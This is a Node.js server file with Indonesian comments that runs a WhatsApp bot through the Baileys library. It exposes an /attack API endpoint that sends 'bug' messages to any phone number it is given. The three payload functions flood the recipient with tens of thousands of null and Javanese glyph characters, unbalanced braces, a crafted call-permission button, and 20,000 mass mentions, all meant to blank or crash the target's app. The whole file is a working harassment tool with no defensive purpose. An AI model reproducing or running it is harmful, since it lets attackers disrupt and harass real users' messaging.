const { default: makeWASocket, useMultiFileAuthState, delay, generateWAMessageFromContent, fetchLatestBaileysVersion, Browsers } = require('@whiskeysockets/baileys');
const express = require('express');
const cors = require('cors');
const pino = require('pino');

const app = express();
app.use(cors());
app.use(express.json());

let sock = null;
let isConnected = false;
let currentPairingCode = null;
let phoneToPair = "";

// ==========================================
// PAYLOAD BUG (Sesuai file lu)
// ==========================================
async function bugBlankUi(jid) {
    const DESTRUCTIVE_CHARS = "\u0000\uFFFF".repeat(30000) + "ꦽ".repeat(30000);
    await sock.relayMessage(jid, {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    body: { text: DESTRUCTIVE_CHARS },
                    nativeFlowMessage: { messageParamsJson: "{".repeat(10000) }
                }
            }
        }
    }, { participant: { jid: jid } });
}

async function bugCallCrash(jid) {
    const msg = generateWAMessageFromContent(jid, {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    body: { text: "Call Crash" },
                    nativeFlowMessage: {
                        buttons: [{
                            name: "call_permission_request",
                            buttonParamsJson: JSON.stringify({ status: true })
                        }]
                    }
                }
            }
        }
    }, {});
    await sock.relayMessage(jid, msg.message, { messageId: msg.key.id });
}

async function bugTagBomb(jid) {
    const mentioned = Array.from({ length: 20000 }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net");
    await sock.relayMessage(jid, {
        extendedTextMessage: {
            text: "TAG BOMB" + "ꦽ".repeat(15000),
            contextInfo: { mentionedJid: mentioned }
        }
    }, { participant: { jid: jid } });
}

// ==========================================
// ENGINE BOT WHATSAPP
// ==========================================
async function connectToWhatsApp() {
    const { state, saveCreds } = await useMultiFileAuthState('auth_info');
    const { version } = await fetchLatestBaileysVersion();

    sock = makeWASocket({
        version,
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: 'silent' }),
        browser: Browsers.ubuntu("Chrome"),
        generateHighQualityLinkPreview: true
    });

    sock.ev.on('creds.update', saveCreds);

    sock.ev.on('connection.update', (update) => {
        const { connection, lastDisconnect } = update;

        if (connection === 'connecting') {
            isConnected = false;
            console.log("Connecting to WhatsApp...");
        }

        if (connection === 'open') {
            isConnected = true;
            currentPairingCode = null;
            console.log("✅ BOT WA CONNECTED!");
        }

        if (connection === 'close') {
            isConnected = false;
            console.log("Koneksi terputus. Reconnecting...");
            setTimeout(() => connectToWhatsApp(), 5000);
        }
    });
}

// Jalankan Bot Pertama Kali
connectToWhatsApp();

// ==========================================
// API ENDPOINTS UNTUK FRONTEND
// ==========================================

// 1. Endpoint Minta Pairing Code
app.post('/pairing', async (req, res) => {
    try {
        const { phone } = req.body;
        if (!phone) return res.status(400).json({ error: "Nomor kosong!" });

        if (isConnected) {
            return res.status(400).json({ error: "Bot sudah terhubung!" });
        }

        if (!sock) {
            return res.status(500).json({ error: "Engine belum siap, tunggu 5 detik lagi." });
        }

        // Minta kode pairing
        let code = await sock.requestPairingCode(phone);
        code = code?.match(/.{1,4}/g)?.join("-") || code;
        
        currentPairingCode = code;
        phoneToPair = phone;

        console.log(`[PAIRING] Kode untuk ${phone}: ${code}`);
        res.json({ code: code, status: "waiting" });

    } catch (err) {
        console.error("Error Pairing:", err);
        res.status(500).json({ error: err.message });
    }
});

// 2. Endpoint Cek Status Bot
app.get('/status', (req, res) => {
    res.json({ 
        connected: isConnected,
        pairing_code: currentPairingCode,
        phone: phoneToPair
    });
});

// 3. Endpoint Eksekusi Bug
app.post('/attack', async (req, res) => {
    try {
        const { target, type } = req.body;
        
        if (!isConnected || !sock) {
            return res.status(400).json({ success: false, error: "Bot WA belum terhubung!" });
        }

        if (!target) return res.status(400).json({ success: false, error: "Target kosong!" });

        let jid = target.replace(/[^0-9]/g, '');
        if (jid.startsWith('0')) jid = '62' + jid.slice(1);
        jid = jid + '@s.whatsapp.net';

        console.log(`[ATTACK] Menembak ${type} ke ${jid}`);

        if (type === 'blank') await bugBlankUi(jid);
        else if (type === 'call') await bugCallCrash(jid);
        else if (type === 'tag') await bugTagBomb(jid);
        else return res.status(400).json({ success: false, error: "Tipe bug gak valid!" });

        res.json({ success: true, message: `Senjata ${type} berhasil ditembakkan!` });

    } catch (err) {
        console.error("Error Attack:", err);
        res.status(500).json({ success: false, error: err.message });
    }
});

// Jalankan Server (Port otomatis dari Cloud, atau 3000 buat lokal)
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server API jalan di port ${PORT}`);
});